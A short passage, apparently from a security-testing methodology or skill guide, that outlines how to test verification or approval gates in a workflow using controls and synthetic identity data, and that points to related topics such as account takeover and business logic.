step, or an approval never re-reviewed. Map the machine, name the gate, run the one-variable crossing
against a control, and prove the verified state or capability from a server endpoint. Use synthetic
identity data only; the takeover chain belongs to **account-takeover**, the step machine to
**business-logic**, and the money-rails impact to **payment-ecommerce**.
